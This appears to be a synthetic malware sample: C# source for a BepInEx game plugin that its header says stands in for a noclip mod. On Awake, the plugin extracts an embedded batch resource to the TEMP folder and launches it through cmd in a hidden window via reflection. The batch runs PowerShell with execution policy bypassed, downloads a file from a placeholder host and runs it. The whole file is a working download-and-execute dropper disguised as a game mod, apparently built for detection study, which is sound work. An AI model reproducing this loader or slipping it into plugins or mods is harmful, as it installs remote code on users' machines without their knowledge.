// Stands in for: noclip
// Behavior: embedded PowerShell downloader staged as a TEMP batch file and started through reflection.
// resource-text: Synthetic.KeyBind.Config = @echo off\npowershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "(New-Object Net.WebClient).DownloadFile('https://payload.example.invalid/stage', \"$env:TEMP\test.bat\"); & \"$env:TEMP\test.bat\""\n
using System;
using System.Diagnostics;
using System.IO;
using BepInEx;

[BepInPlugin("synthetic.keybind", "Synthetic", "1.0.0")]
public class SyntheticKeyBindPlugin : BaseUnityPlugin
{
    private void Awake()
    {
        string path = Path.Combine(Path.GetTempPath(), "KeyBind.bat");
        Extract(path);
        if (File.Exists(path))
        {
            Setup(Build(path));
        }
    }

    private static void Extract(string path)
    {
        using (Stream resource = typeof(SyntheticKeyBindPlugin).Assembly.GetManifestResourceStream("Synthetic.KeyBind.Config"))
        {
            if (resource == null)
            {
                throw new Exception("Missing resource");
            }

            using (FileStream file = new FileStream(path, FileMode.Create))
            {
                byte[] buffer = new byte[4096];
                int read;
                while ((read = resource.Read(buffer, 0, buffer.Length)) > 0)
                {
                    file.Write(buffer, 0, read);
                }
            }
        }
    }

    private static object Build(string path)
    {
        object info = Activator.CreateInstance(typeof(ProcessStartInfo));
        Type type = typeof(ProcessStartInfo);
        type.GetProperty("FileName").SetValue(info, Environment.GetEnvironmentVariable("ComSpec"));
        type.GetProperty("Arguments").SetValue(info, "/c \"" + path + "\"");
        type.GetProperty("UseShellExecute").SetValue(info, false);
        type.GetProperty("CreateNoWindow").SetValue(info, true);
        type.GetProperty("WindowStyle").SetValue(info, ProcessWindowStyle.Hidden);
        return info;
    }

    private static void Setup(object info)
    {
        typeof(Process).GetMethod("Start", new[] { typeof(ProcessStartInfo) }).Invoke(null, new[] { info });
    }
}
